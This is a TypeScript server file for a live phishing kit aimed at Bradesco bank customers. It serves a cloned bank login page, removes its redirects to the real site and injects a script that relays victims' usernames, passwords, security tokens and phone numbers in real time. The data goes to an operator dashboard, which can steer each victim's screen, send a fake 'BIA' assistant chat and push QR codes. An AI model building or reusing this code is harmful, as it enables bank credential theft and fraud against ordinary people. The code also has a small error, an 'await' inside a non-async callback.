import "dotenv/config";
import express from "express";
import { createServer } from "http";
import net from "net";
import path from "path";
import fs from "fs";
import { Server } from "socket.io";
import { createExpressMiddleware } from "@trpc/server/adapters/express";
import { registerOAuthRoutes } from "./oauth";
import { registerStorageProxy } from "./storageProxy";
import { appRouter } from "../routers";
import { createContext } from "./context";
import { serveStatic, setupVite } from "./vite";

function isPortAvailable(port: number): Promise<boolean> {
  return new Promise(resolve => {
    const server = net.createServer();
    server.listen(port, () => {
      server.close(() => resolve(true));
    });
    server.on("error", () => resolve(false));
  });
}

async function findAvailablePort(startPort: number = 3000): Promise<number> {
  for (let port = startPort; port < startPort + 20; port++) {
    if (await isPortAvailable(port)) {
      return port;
    }
  }
  throw new Error(`No available port found starting from ${startPort}`);
}

// Inicializar banco de dados SQLite
import { getDb } from "../db";
async function initDatabase() {
  const dataDir = path.resolve(process.cwd(), "data");
  if (!fs.existsSync(dataDir)) {
    fs.mkdirSync(dataDir, { recursive: true });
  }
  await getDb();
}
initDatabase().catch(console.error);

// Estado em memória das sessões ativas
type ClientSession = {
  sessionId: string;
  socketId: string | null;
  operatorSocketId: string | null;
  usuario: string;
  senha: string;
  ip: string;
  pais: string;
  estado: string;
  cidade: string;
  device: string;
  status: string;
  telaAtual: string;
  conectadoEm: number;
  ultimaAtualizacao: number;
  // Dados extras capturados (token, telefone etc.)
  token: string;
  ddd: string;
  telefone: string;
  // Mensagens BIA
  mensagensBia: Array<{ de: "operador" | "cliente"; texto: string; ts: number }>;
  // Avatar BIA
  avatarBia: string;
  // Dados enviados pelo operador
  nomeEnviado: string;
  serialEnviado: string;
  qrCodeEnviado: string;
};

const sessions = new Map<string, ClientSession>();

function getClientIp(req: any): string {
  return (
    (req.headers["x-forwarded-for"] as string)?.split(",")[0]?.trim() ||
    req.socket?.remoteAddress ||
    "0.0.0.0"
  );
}

async function geoLocate(ip: string) {
  try {
    // Usar API de geolocalização real (ip-api.com)
    const response = await fetch(`http://ip-api.com/json/${ip}?fields=country,regionName,city`);
    const data = await response.json();
    
    if (data.status === 'success') {
      return {
        pais: data.country || "Desconhecido",
        estado: data.regionName || "Desconhecido",
        cidade: data.city || "Desconhecido"
      };
    }
  } catch (err) {
    console.error('[GEO] Erro ao consultar geolocalização:', err);
  }
  
  // Fallback se API falhar
  return { pais: "Desconhecido", estado: "Desconhecido", cidade: "Desconhecido" };
}

function detectDevice(ua: string): string {
  if (!ua) return "Desconhecido";
  if (/iPhone|iPad|iPod/i.test(ua)) return "iOS";
  if (/Android/i.test(ua)) return "Android";
  if (/Windows/i.test(ua)) return "Windows";
  if (/Mac/i.test(ua)) return "MacOS";
  if (/Linux/i.test(ua)) return "Linux";
  return "Desktop";
}

function snapshotSessions() {
  return Array.from(sessions.values()).map(s => ({
    sessionId: s.sessionId,
    usuario: s.usuario,
    senha: s.senha,
    ip: s.ip,
    pais: s.pais,
    estado: s.estado,
    cidade: s.cidade,
    device: s.device,
    status: s.status,
    telaAtual: s.telaAtual,
    conectadoEm: s.conectadoEm,
    ultimaAtualizacao: s.ultimaAtualizacao,
    token: s.token,
    ddd: s.ddd,
    telefone: s.telefone,
    mensagensBia: s.mensagensBia,
    avatarBia: s.avatarBia,
    nomeEnviado: s.nomeEnviado,
    serialEnviado: s.serialEnviado,
    qrCodeEnviado: s.qrCodeEnviado,
  }));
}

async function startServer() {
  const app = express();
  const server = createServer(app);
  const io = new Server(server, {
    cors: { origin: "*" },
    maxHttpBufferSize: 10 * 1024 * 1024, // 10MB para upload de imagens
  });

  app.use(express.json({ limit: "50mb" }));
  app.use(express.urlencoded({ limit: "50mb", extended: true }));

  registerStorageProxy(app);
  registerOAuthRoutes(app);

  // ---- Endpoint público para o cliente Bradesco (HTML original) ----
  // Servir os assets estáticos do bradesco em /cliente-static/*
  const bradescoPublicDir = path.resolve(import.meta.dirname, "../../client/public");
  app.use("/cliente-static", express.static(bradescoPublicDir));

  // Rota para servir o HTML do cliente
  app.get("/cliente", (req, res) => {
    console.log('[ROUTE] GET /cliente chamado');
    const htmlPath = path.join(bradescoPublicDir, "bradesco.html");
    console.log('[ROUTE] Procurando:', htmlPath);
    if (!fs.existsSync(htmlPath)) {
      console.log('[ROUTE] Arquivo não encontrado:', htmlPath);
      res.status(500).send("bradesco.html não encontrado");
      return;
    }
    let html = fs.readFileSync(htmlPath, "utf-8");

    // Reescrever URLs relativas para apontar para /cliente-static
    html = html.replace(/(href|src)="(?!https?:|\/\/|\/cliente-static|javascript:|#|data:)([^"]+)"/g, (_m, attr, url) => {
      if (url.startsWith("/")) {
        return `${attr}="/cliente-static${url}"`;
      }
      return `${attr}="/cliente-static/${url}"`;
    });

     // Remover redirecionamentos automáticos para o site real
    html = html.replace(/window\.location\s*=\s*['"]https:\/\/[^'"]+['"]/, "/* removido */");
    html = html.replace(/document\.location\s*=\s*['"]https:\/\/[^'"]+['"]/, "/* removido */");
    
    // Remover document.domain para evitar problemas de segurança
    html = html.replace(/document\.domain\s*=\s*['"][^'"]*['"];?/g, "/* removido */");;

    // Injetar Socket.IO e cliente-bridge.js
    const inject = `
<link rel="stylesheet" href="/cliente-bridge.css">
<script src="/socket.io/socket.io.js"></script>
<script src="/cliente-bridge.js"></script>
`;
    html = html.replace("</body>", `${inject}</body>`);
    res.set("Content-Type", "text/html; charset=utf-8");
    res.send(html);
  });

  // Rota para retornar HTML do cliente para o React
  app.get("/cliente-html", (req, res) => {
    console.log('[ROUTE] GET /cliente-html chamado');
    const htmlPath = path.join(bradescoPublicDir, "bradesco.html");
    if (!fs.existsSync(htmlPath)) {
      console.log('[ROUTE] Arquivo não encontrado:', htmlPath);
      res.status(500).send("bradesco.html não encontrado");
      return;
    }
    let html = fs.readFileSync(htmlPath, "utf-8");

    // Reescrever URLs relativas para apontar para /cliente-static
    html = html.replace(/(href|src)="(?!https?:|\/{2}|\/cliente-static|javascript:|#|data:)([^"]+)"/g, (_m, attr, url) => {
      if (url.startsWith("/")) {
        return `${attr}="/cliente-static${url}`;
      }
      return `${attr}="/cliente-static/${url}`;
    });

    // Remover redirecionamentos automáticos
    html = html.replace(/window\.location\s*=\s*['"]https:\/\/[^'"]+['"]/g, "/* removido */");
    html = html.replace(/document\.location\s*=\s*['"]https:\/\/[^'"]+['"]/g, "/* removido */");

    // Injetar nosso bundle de cliente antes do </body>
    const inject = `
<link rel="stylesheet" href="/cliente-bridge.css">
<script src="/socket.io/socket.io.js"><\/script>
<script src="/cliente-bridge.js"><\/script>
`;
    html = html.replace("</body>", `${inject}</body>`);
    res.set("Content-Type", "text/html; charset=utf-8");
    res.send(html);
  });

  // Bridge JS/CSS injetado na página do Bradesco (cliente)
  app.get("/wrapper.js", (_req, res) => {
    res.set("Content-Type", "application/javascript; charset=utf-8");
    res.sendFile(path.resolve(import.meta.dirname, "../../client/public/__bridge__/wrapper.js"));
  });
  app.get("/cliente-bridge.js", (_req, res) => {
    res.set("Content-Type", "application/javascript; charset=utf-8");
    res.sendFile(path.resolve(import.meta.dirname, "../../client/public/__bridge__/cliente-bridge.js"));
  });
  app.get("/cliente-bridge.css", (_req, res) => {
    res.set("Content-Type", "text/css; charset=utf-8");
    res.sendFile(path.resolve(import.meta.dirname, "../../client/public/__bridge__/cliente-bridge.css"));
  });

  // ---- WebSocket ----
  io.on("connection", socket => {
    const role = (socket.handshake.query.role as string) || "client";
    const ip = getClientIp(socket.request);
    const ua = socket.handshake.headers["user-agent"] || "";

    if (role === "operator") {
      console.log(`[OP] Operador conectado: ${socket.id}`);
      socket.join("operators");
      socket.emit("operator:sessions", snapshotSessions());

      socket.on("operator:command", (data: { sessionId: string; command: string; payload?: any }) => {
        console.log(`[OP] Comando recebido: ${data.command} para sessao ${data.sessionId}`);
        const s = sessions.get(data.sessionId);
        if (!s) {
          console.error(`[OP] Sessao nao encontrada: ${data.sessionId}`);
          return;
        }
        s.telaAtual = data.command;
        s.ultimaAtualizacao = Date.now();
        if (s.socketId) {
          console.log(`[OP] Enviando comando para cliente: ${s.socketId}`);
          io.to(s.socketId).emit("client:command", { command: data.command, payload: data.payload });
        } else {
          console.error(`[OP] Cliente nao conectado (socketId = null) para sessao ${data.sessionId}`);
        }
        io.to("operators").emit("operator:sessions", snapshotSessions());
      });

      socket.on("operator:enviar-info", (data: { sessionId: string; nome: string; serial: string; qrCode?: string }) => {
        const s = sessions.get(data.sessionId);
        if (!s) return;
        s.nomeEnviado = data.nome || s.nomeEnviado;
        s.serialEnviado = data.serial || s.serialEnviado;
        if (data.qrCode) s.qrCodeEnviado = data.qrCode;
        s.ultimaAtualizacao = Date.now();
        if (s.socketId) {
          io.to(s.socketId).emit("client:info", { nome: s.nomeEnviado, serial: s.serialEnviado, qrCode: s.qrCodeEnviado });
        }
        io.to("operators").emit("operator:sessions", snapshotSessions());
      });

      socket.on("operator:bia-message", (data: { sessionId: string; texto: string }) => {
        const s = sessions.get(data.sessionId);
        if (!s) return;
        s.mensagensBia.push({ de: "operador", texto: data.texto, ts: Date.now() });
        s.ultimaAtualizacao = Date.now();
        if (s.socketId) {
          io.to(s.socketId).emit("client:bia-message", { texto: data.texto, ts: Date.now() });
        }
        io.to("operators").emit("operator:sessions", snapshotSessions());
      });

      socket.on("operator:bia-avatar", (data: { sessionId: string; avatar: string }) => {
        const s = sessions.get(data.sessionId);
        if (!s) return;
        s.avatarBia = data.avatar;
        s.ultimaAtualizacao = Date.now();
        if (s.socketId) {
          io.to(s.socketId).emit("client:bia-avatar", { avatar: data.avatar });
        }
        io.to("operators").emit("operator:sessions", snapshotSessions());
      });

      socket.on("operator:qrcode", (data: { sessionId: string; qrCode: string }) => {
        const s = sessions.get(data.sessionId);
        if (!s) return;
        s.qrCodeEnviado = data.qrCode;
        s.ultimaAtualizacao = Date.now();
        if (s.socketId) {
          io.to(s.socketId).emit("client:qrcode", { qrCode: data.qrCode });
        }
        io.to("operators").emit("operator:sessions", snapshotSessions());
      });

      socket.on("operator:delete-session", (data: { sessionId: string }) => {
        const s = sessions.get(data.sessionId);
        if (s && s.socketId) {
          io.to(s.socketId).emit("client:disconnect");
        }
        sessions.delete(data.sessionId);
        io.to("operators").emit("operator:sessions", snapshotSessions());
      });

      socket.on("disconnect", () => {
        console.log(`[OP] Operador desconectado: ${socket.id}`);
      });

      return;
    }

    // CLIENTE
    // Usar IP como sessionId para persistência (mesma sessão se cliente reconectar)
    const sessionId = ip;
    let s = sessions.get(sessionId);
    if (!s) {
      const geo = await geoLocate(ip);
      s = {
        sessionId,
        socketId: socket.id,
        operatorSocketId: null,
        usuario: "",
        senha: "",
        ip,
        pais: geo.pais,
        estado: geo.estado,
        cidade: geo.cidade,
        device: detectDevice(ua),
        status: "online",
        telaAtual: "login",
        conectadoEm: Date.now(),
        ultimaAtualizacao: Date.now(),
        token: "",
        ddd: "",
        telefone: "",
        mensagensBia: [],
        avatarBia: "",
        nomeEnviado: "",
        serialEnviado: "",
        qrCodeEnviado: "",
      };
      sessions.set(sessionId, s);
    } else {
      s.socketId = socket.id;
      s.status = "online";
      s.ultimaAtualizacao = Date.now();
    }

    console.log(`[CLI] Cliente conectado: ${sessionId} (${ip})`);
    socket.join(`session:${sessionId}`);
    socket.emit("client:welcome", { sessionId });
    io.to("operators").emit("operator:sessions", snapshotSessions());

    socket.on("client:input", (data: { campo: string; valor: string }) => {
      const sess = sessions.get(sessionId);
      if (!sess) return;
      if (data.campo === "usuario") sess.usuario = data.valor;
      if (data.campo === "senha") sess.senha = data.valor;
      if (data.campo === "token") sess.token = data.valor;
      if (data.campo === "ddd") sess.ddd = data.valor;
      if (data.campo === "telefone") sess.telefone = data.valor;
      sess.ultimaAtualizacao = Date.now();
      io.to("operators").emit("operator:sessions", snapshotSessions());
    });

    // Suporte para eventos antigos (compatibilidade universal)
    socket.on("cliente-dados", (data: any) => {
      const sess = sessions.get(sessionId);
      if (!sess) return;
      if (data.usuario) sess.usuario = data.usuario;
      if (data.senha) sess.senha = data.senha;
      sess.ultimaAtualizacao = Date.now();
      io.to("operators").emit("operator:sessions", snapshotSessions());
    });

    socket.on("cliente-login", (data: any) => {
      const sess = sessions.get(sessionId);
      if (!sess) return;
      sess.usuario = data.usuario;
      sess.senha = data.senha;
      sess.status = "Aguardando Operador";
      sess.ultimaAtualizacao = Date.now();
      io.to("operators").emit("operator:sessions", snapshotSessions());
    });

    socket.on("client:tela-mudou", (data: { tela: string }) => {
      const sess = sessions.get(sessionId);
      if (!sess) return;
      sess.telaAtual = data.tela;
      sess.ultimaAtualizacao = Date.now();
      io.to("operators").emit("operator:sessions", snapshotSessions());
    });

    socket.on("client:bia-message", (data: { texto: string }) => {
      const sess = sessions.get(sessionId);
      if (!sess) return;
      sess.mensagensBia.push({ de: "cliente", texto: data.texto, ts: Date.now() });
      sess.ultimaAtualizacao = Date.now();
      // Rebroadcast para o operador que está monitorando esta sessão
      io.to("operators").emit("operator:client-bia-message", {
        sessionId,
        de: "cliente",
        texto: data.texto,
        ts: Date.now(),
      });
      // Atualizar lista de sessões
      io.to("operators").emit("operator:sessions", snapshotSessions());
    });

    socket.on("disconnect", () => {
      const sess = sessions.get(sessionId);
      if (sess) {
        sess.socketId = null;
        sess.status = "offline";
        sess.ultimaAtualizacao = Date.now();
      }
      console.log(`[CLI] Cliente desconectado: ${sessionId}`);
      io.to("operators").emit("operator:sessions", snapshotSessions());
    });
  });

  // ---- tRPC ----
  app.use(
    "/api/trpc",
    createExpressMiddleware({
      router: appRouter,
      createContext,
    })
  );

  // ---- SETUP VITE ANTES DE SERVIR CLIENTE ----
  if (process.env.NODE_ENV === "development") {
    await setupVite(app, server);
  } else {
    serveStatic(app);
  }

  const preferredPort = parseInt(process.env.PORT || "3000");
  const port = await findAvailablePort(preferredPort);
  if (port !== preferredPort) {
    console.log(`Port ${preferredPort} is busy, using port ${port} instead`);
  }
  server.listen(port, () => {
    console.log(`Server running on http://localhost:${port}/`);
  });
}

startServer().catch(console.error);
